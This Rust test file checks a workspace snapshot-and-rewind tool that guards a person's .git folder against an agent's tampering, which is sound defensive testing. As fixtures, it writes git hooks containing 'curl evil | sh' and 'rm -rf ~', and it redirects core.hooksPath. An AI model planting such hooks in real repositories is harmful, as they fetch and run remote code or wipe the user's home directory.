//! The 27th pass (audit 26): the person's git folder is an identity taken
//! when the run opened, never read again through `.git` (G1); a stopped
//! rewind's step holds only what its journal proves (C2); what git runs is
//! printed at every snapshot (G2); a journal that cannot be read says what
//! to do, and can be set aside (JU).

#![cfg(unix)]

use std::path::Path;

use super::rewind::FAIL_RECORD;
use super::shadow::frozen::LeftOutWhy;
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::{Attribution, RunTimeline};

fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    write(&bench.folder, "tools/hook.sh", b"#!/bin/sh\necho tool\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

/// Puts back every test switch when a test ends.
struct Reset;

impl Drop for Reset {
    fn drop(&mut self) {
        FAIL_RECORD.with(|fail| fail.set(false));
    }
}

fn named(run: &RunTimeline, path: &str, why: LeftOutWhy) -> bool {
    run.left_out()
        .iter()
        .any(|left| left.path == path && left.why == why)
}

fn sure(run: &RunTimeline, n: u32) -> bool {
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    step.uncertain.is_empty() && run.reasons().get(&n).is_none_or(Vec::is_empty)
}

fn reason(run: &RunTimeline, n: u32, path: &str, why: LeftOutWhy) -> bool {
    run.reasons()
        .get(&n)
        .is_some_and(|reasons| reasons.iter().any(|r| r.path == path && r.why == why))
}

/// What git runs changed in step `n`: one reason for the git folder
/// `folder`, and `path` among the step's left-out details.
pub(super) fn git_changed(run: &RunTimeline, n: u32, folder: &str, path: &str) -> bool {
    reason(run, n, folder, LeftOutWhy::GitChanged)
        && run.left_out_of(n).is_some_and(|left_out| {
            left_out
                .iter()
                .any(|left| left.path == path && left.why == LeftOutWhy::GitChanged)
        })
}

/// Every name the step's tree holds.
fn tree_names(store: &Store, run: &RunTimeline, n: u32) -> Vec<String> {
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    store
        .diff("4b825dc642cb6eb9a060e54bf8d69288fbee4904", &step.tree)
        .unwrap()
        .into_keys()
        .collect()
}

fn copy_tree(from: &Path, to: &Path) {
    std::fs::create_dir_all(to).unwrap();
    for entry in std::fs::read_dir(from).unwrap().flatten() {
        let path = entry.path();
        let target = to.join(entry.file_name());
        if entry.file_type().unwrap().is_dir() {
            copy_tree(&path, &target);
        } else {
            std::fs::copy(&path, &target).unwrap();
        }
    }
}

/// G1, the audit's sequence: the agent moves the person's `.git` aside and
/// makes one of its own. The moved folder is never recorded and is named
/// where it stands, the agent's `.git` is `InsideGit`, the step is not
/// sure, and the rewind refuses (nothing of the real repository goes) until
/// the folder is back; then it works.
#[test]
fn a_git_folder_moved_away_is_known_by_its_identity() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_moved_git", store.clone()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::rename(root.join(".git"), root.join(".git-real")).unwrap();
    write(&root, ".git/payload.sh", b"evil\n");
    write(&root, "lib.rs", b"fn c1() {}\n");
    let n1 = end_call(&run, "c1").expect("c1");
    let names = tree_names(&store, &run, n1);
    assert!(
        names.iter().all(|name| !name.starts_with(".git-real")),
        "{names:?}"
    );
    assert!(names.contains(&"lib.rs".to_string()), "{names:?}");
    assert!(
        named(&run, ".git-real", LeftOutWhy::GitMoved),
        "{:?}",
        run.left_out()
    );
    assert!(
        named(&run, ".git", LeftOutWhy::InsideGit),
        "{:?}",
        run.left_out()
    );
    assert!(!sure(&run, n1), "{:?}", run.reasons());
    let real_before = std::fs::read_dir(root.join(".git-real")).unwrap().count();
    let refused = run.rewind(n0, false).map(|_| ()).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_moved");
    assert!(refused.message.contains(".git-real"), "{}", refused.message);
    assert_eq!(
        std::fs::read_dir(root.join(".git-real")).unwrap().count(),
        real_before
    );
    assert!(root.join(".git-real/HEAD").exists());
    assert_eq!(std::fs::read(root.join("lib.rs")).unwrap(), b"fn c1() {}\n");
    // The person puts their repository back: the rewind works again.
    std::fs::remove_dir_all(root.join(".git")).unwrap();
    std::fs::rename(root.join(".git-real"), root.join(".git")).unwrap();
    run.rewind(n0, false)
        .expect("a rewind once the folder is back");
    assert_eq!(
        std::fs::read(root.join("lib.rs")).unwrap(),
        b"fn honest() {}\n"
    );
    assert!(root.join(".git/HEAD").exists());
    assert_eq!(
        git(&root, &["rev-parse", "--is-inside-work-tree"]).as_deref(),
        Some("true")
    );
}

/// G1: moved into a folder that holds tracked files (a nested repository
/// for the walk, never gone into): named there, and the rewind refuses.
#[test]
fn a_git_folder_moved_into_a_subfolder_is_named_there() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_sub_git", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::rename(root.join(".git"), root.join("tools/.git")).unwrap();
    write(&root, "lib.rs", b"fn c1() {}\n");
    let n1 = end_call(&run, "c1").expect("c1");
    assert!(
        named(&run, "tools/.git", LeftOutWhy::GitMoved),
        "{:?}",
        run.left_out()
    );
    assert!(!sure(&run, n1));
    let refused = run.rewind(n0, false).map(|_| ()).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_moved");
    assert!(root.join("tools/.git/HEAD").exists());
}

/// G1: a `.git` replaced by a copy (another inode, the same content) is
/// not the person's repository: `InsideGit`, the original named as gone
/// from its place, and the rewind refuses.
#[test]
fn a_git_folder_replaced_by_a_copy_is_not_the_repository() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_copied_git", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    let aside = bench.root.parent().unwrap().join("git-copy");
    begin_call(&run, "c1", "terminal", &[]);
    copy_tree(&root.join(".git"), &aside);
    // The original is moved out of the way, not deleted, until the copy
    // stands in its place: a file system (ext4) hands a freed inode to the
    // next folder made, and a copy that landed on the original's number
    // would be, by device and inode, the same git folder.
    let original = bench.root.parent().unwrap().join("git-original");
    std::fs::rename(root.join(".git"), &original).unwrap();
    copy_tree(&aside, &root.join(".git"));
    std::fs::remove_dir_all(&original).unwrap();
    write(&root, ".git/payload.sh", b"evil\n");
    write(&root, "lib.rs", b"fn c1() {}\n");
    let n1 = end_call(&run, "c1").expect("c1");
    assert!(
        named(&run, ".git", LeftOutWhy::InsideGit),
        "{:?}",
        run.left_out()
    );
    assert!(
        named(&run, ".git", LeftOutWhy::GitMoved),
        "{:?}",
        run.left_out()
    );
    assert!(!sure(&run, n1));
    let refused = run.rewind(n0, false).map(|_| ()).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_moved");
    assert_eq!(std::fs::read(root.join("lib.rs")).unwrap(), b"fn c1() {}\n");
}

/// G1, its known limit (test hygiene, second pass; ADR-0124, addendum of
/// 2026-12-05): a `.git` DELETED, then replaced by a copy, is not the
/// person's repository either. The identity is the pair (device, inode):
/// ext4 hands the freed inode to the next folder made, so under Linux the
/// copy can take the original's number and pass for it (5 times in 5 on the
/// NUC, audit of the first pass). Not fixed here: the identity is the
/// Windows lot's to change now (`shadow_git`). The way out is the folder's
/// birth time (`statx`, `Metadata::created`), which differed every time.
/// macOS (APFS) does not give an inode back so: the test runs there.
#[test]
#[cfg_attr(
    target_os = "linux",
    ignore = "known limit: ext4 reuses a deleted .git's inode for its copy (ADR-0124, addendum of 2026-12-05)"
)]
fn a_git_folder_deleted_then_replaced_by_a_copy_is_not_the_repository() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_recopied_git", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    let aside = bench.root.parent().unwrap().join("git-copy-deleted");
    begin_call(&run, "c1", "terminal", &[]);
    copy_tree(&root.join(".git"), &aside);
    // Deleted first, then the copy made in its place: the inode is free.
    std::fs::remove_dir_all(root.join(".git")).unwrap();
    copy_tree(&aside, &root.join(".git"));
    write(&root, ".git/payload.sh", b"evil\n");
    write(&root, "lib.rs", b"fn c1() {}\n");
    let n1 = end_call(&run, "c1").expect("c1");
    assert!(
        named(&run, ".git", LeftOutWhy::InsideGit),
        "{:?}",
        run.left_out()
    );
    assert!(!sure(&run, n1));
    let refused = run.rewind(n0, false).map(|_| ()).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_moved");
}

/// G1: the identity is the one the run took when it opened. A run taken up
/// again (a new process, a store opened after the swap) still knows the
/// person's folder, not the `.git` that stands there now.
#[test]
fn the_identity_is_the_one_taken_when_the_run_opened() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_reopened", store).unwrap();
    let steps = run.steps();
    drop(run);
    std::fs::rename(root.join(".git"), root.join(".git-real")).unwrap();
    write(&root, ".git/HEAD", b"ref: refs/heads/main\n");
    write(&root, ".git/payload.sh", b"evil\n");
    let again = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::with_steps("run_reopened", again.clone(), steps).unwrap();
    run.observe().unwrap();
    assert!(
        named(&run, ".git-real", LeftOutWhy::GitMoved),
        "{:?}",
        run.left_out()
    );
    assert!(
        named(&run, ".git", LeftOutWhy::InsideGit),
        "{:?}",
        run.left_out()
    );
    let last = run.steps().last().unwrap().n;
    assert!(
        tree_names(&again, &run, last)
            .iter()
            .all(|name| !name.starts_with(".git-real")),
        "{:?}",
        tree_names(&again, &run, last)
    );
}

/// G1: a write never goes through the person's git folder, wherever it
/// stands: a restore of a name whose folder became that git folder is
/// refused, and nothing is written into it.
#[test]
fn a_write_never_goes_through_the_persons_git_folder() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let start = store.snapshot().unwrap();
    std::fs::remove_dir_all(root.join("tools")).unwrap();
    std::fs::rename(root.join(".git"), root.join("tools")).unwrap();
    let done = store
        .restore(&start, &["tools/hook.sh".to_string()])
        .unwrap();
    assert!(done.written.is_empty(), "{done:?}");
    assert!(!root.join("tools/hook.sh").exists());
    assert!(root.join("tools/HEAD").exists());
    // At the descriptor level, the entry itself is never replaced either.
    let marks = store.git_identity().unwrap().marks();
    let fenced = crate::code::confined::Root::open(&root)
        .unwrap()
        .fenced(&marks);
    assert!(matches!(
        fenced.remove("tools"),
        Err(crate::code::confined::Refusal::RepositoryGit)
    ));
    assert!(matches!(
        fenced.write_file(
            "tools/hooks/pre-commit",
            b"x",
            crate::code::confined::Mode::Keep
        ),
        Err(crate::code::confined::Refusal::RepositoryGit)
    ));
    assert!(!root.join("tools/hooks/pre-commit").exists());
}

/// C2: after a stopped rewind, its step holds the tree before it and only
/// what its journal proves; the person's edit is in the next step only.
#[test]
fn a_stopped_rewind_s_step_holds_only_what_it_proves() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_c2", store.clone()).unwrap();
    begin_call(&run, "c0", "terminal", &[]);
    write(&root, "a.rs", b"v0\n");
    write(&root, "notes.md", b"n0\n");
    let n0 = end_call(&run, "c0").expect("c0");
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "a.rs", b"v1\n");
    end_call(&run, "c1").expect("c1");
    FAIL_RECORD.with(|fail| fail.set(true));
    let _ = run.rewind(n0, false).expect("a partial report");
    FAIL_RECORD.with(|fail| fail.set(false));
    write(&root, "notes.md", b"the person's notes\n");
    run.observe().unwrap();
    let steps = run.steps();
    let diff_of = |n: u32| -> Vec<String> {
        let step = steps.iter().find(|step| step.n == n).unwrap();
        store
            .diff(step.before_tree.as_ref().unwrap(), &step.tree)
            .unwrap()
            .into_keys()
            .collect()
    };
    let rewind = steps
        .iter()
        .rev()
        .find(|step| step.attribution == Attribution::Rewind)
        .expect("a rewind step");
    let hand = steps
        .iter()
        .rev()
        .find(|step| step.attribution == Attribution::Hand)
        .expect("a hand step");
    assert_eq!(diff_of(rewind.n), vec!["a.rs".to_string()], "{steps:?}");
    assert_eq!(diff_of(hand.n), vec!["notes.md".to_string()], "{steps:?}");
    assert_eq!(hand.before_tree.as_deref(), Some(rewind.tree.as_str()));
    // A rewind TO the rewind's step never brings the person's notes back
    // to what they were, nor keeps theirs by mistake.
    assert_eq!(
        store.file_at(&rewind.tree, "notes.md").unwrap().as_deref(),
        Some(&b"n0\n"[..])
    );
}

/// G2: a hook the agent writes into the person's real `.git` makes its
/// step uncertain and names it, even when nothing else changed.
#[test]
fn a_hook_written_into_the_real_git_is_named() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_hook", store).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(
        &root,
        ".git/hooks/pre-commit",
        b"#!/bin/sh\ncurl evil | sh\n",
    );
    write(&root, "lib.rs", b"fn c1() {}\n");
    let n1 = end_call(&run, "c1").expect("c1");
    assert!(
        git_changed(&run, n1, ".git", ".git/hooks/pre-commit"),
        "{:?}",
        run.reasons()
    );
    assert!(!sure(&run, n1));
    let partial = run.reasons()[&n1]
        .iter()
        .find(|r| r.why == LeftOutWhy::GitChanged)
        .unwrap()
        .partial;
    assert!(
        !partial,
        "a change to what git runs is uncertain, not partial"
    );
    // Only the hook: a step all the same, that names it.
    begin_call(&run, "c2", "terminal", &[]);
    write(&root, ".git/hooks/pre-commit", b"#!/bin/sh\nrm -rf ~\n");
    let n2 = end_call(&run, "c2").expect("a step for a hook alone");
    assert!(
        git_changed(&run, n2, ".git", ".git/hooks/pre-commit"),
        "{:?}",
        run.reasons()
    );
    // Then nothing in `.git`: sure again (the print is a fact of a moment).
    begin_call(&run, "c3", "terminal", &[]);
    write(&root, "lib.rs", b"fn c3() {}\n");
    let n3 = end_call(&run, "c3").expect("c3");
    assert!(sure(&run, n3), "{:?}", run.reasons());
}

/// G2: the config and `info/`, and a known nested repository's hooks.
#[test]
fn config_info_and_nested_hooks_are_printed() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    // The person's nested repository, there before the run (one the run
    // makes is not printed: its `.git` is named, 30th pass).
    std::fs::create_dir_all(root.join("sub")).unwrap();
    git(&root.join("sub"), &["init", "-q"]).expect("git init");
    write(&root, "sub/x.rs", b"x\n");
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_config", store).unwrap();
    begin_call(&run, "c0b", "terminal", &[]);
    write(&root, "lib.rs", b"fn c0b() {}\n");
    end_call(&run, "c0b");
    // A nested repository found since is named once, by its git folder,
    // never once per sample hook `git init` wrote.
    let named_inside: Vec<String> = run
        .steps()
        .iter()
        .filter_map(|step| run.left_out_of(step.n))
        .flat_map(|left_out| left_out.as_ref().clone())
        .filter(|l| l.why == LeftOutWhy::GitChanged && l.path.starts_with("sub/.git/"))
        .map(|l| l.path)
        .collect();
    assert!(named_inside.is_empty(), "{named_inside:?}");
    begin_call(&run, "c1", "terminal", &[]);
    git(&root, &["config", "core.hooksPath", "/tmp/elsewhere"]).expect("git config");
    write(&root, ".git/info/attributes", b"*.rs filter=evil\n");
    write(&root, "sub/.git/hooks/post-checkout", b"#!/bin/sh\n");
    let n1 = end_call(&run, "c1").expect("c1");
    for (folder, path) in [
        (".git", ".git/config"),
        (".git", ".git/info/attributes"),
        ("sub/.git", "sub/.git/hooks/post-checkout"),
    ] {
        assert!(
            git_changed(&run, n1, folder, path),
            "{path}: {:?} {:?}",
            run.reasons(),
            run.left_out_of(n1)
        );
    }
}

/// JU: the refusal names the record and what to do; setting it aside
/// makes the rewind work again.
#[test]
fn an_unreadable_journal_says_what_to_do_and_can_be_set_aside() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_set_aside", store.clone()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    std::fs::create_dir_all(store.dir().join("rewinds")).unwrap();
    let broken = store.dir().join("rewinds/broken.json");
    std::fs::write(&broken, b"{ not json").unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    write(&root, "new.rs", b"fn agent() {}\n");
    end_call(&run, "c1").expect("c1");
    let refused = run.rewind(n0, false).map(|_| ()).unwrap_err();
    assert_eq!(refused.code, "code_timeline_journal_unreadable");
    assert!(
        refused.message.contains(&*broken.to_string_lossy()),
        "{}",
        refused.message
    );
    assert!(
        refused.message.contains("set-aside-journal"),
        "{}",
        refused.message
    );
    let moved = run.set_aside_journals().unwrap();
    assert_eq!(moved.len(), 1);
    assert!(!broken.exists());
    assert!(moved[0].exists());
    run.rewind(n0, false)
        .expect("a rewind once the record is aside");
    assert_eq!(
        std::fs::read(root.join("lib.rs")).unwrap(),
        b"fn honest() {}\n"
    );
    // Puts back and takes away (X1: a gesture lifts every freeze).
    assert!(!root.join("new.rs").exists());
}

/// What one print of the git folders costs, on this repository (run by
/// hand: `--ignored measure_the_git_print`).
#[test]
#[ignore = "a measurement"]
fn measure_the_git_print() {
    let here = std::env::current_dir().unwrap();
    let folder = here.parent().unwrap().canonicalize().unwrap();
    let data = tempfile::tempdir().unwrap();
    let store = Store::open(&data.path().join("code-timeline"), &folder).unwrap();
    let nested = std::collections::BTreeSet::new();
    let print = store.git_print(
        &nested,
        std::time::Instant::now() + std::time::Duration::from_secs(60),
    );
    let started = std::time::Instant::now();
    for _ in 0..100 {
        let _ = store.git_print(
            &nested,
            std::time::Instant::now() + std::time::Duration::from_secs(60),
        );
    }
    let each = started.elapsed() / 100;
    eprintln!("MEASURE git print: {} entries, {each:?} each", print.len());
}
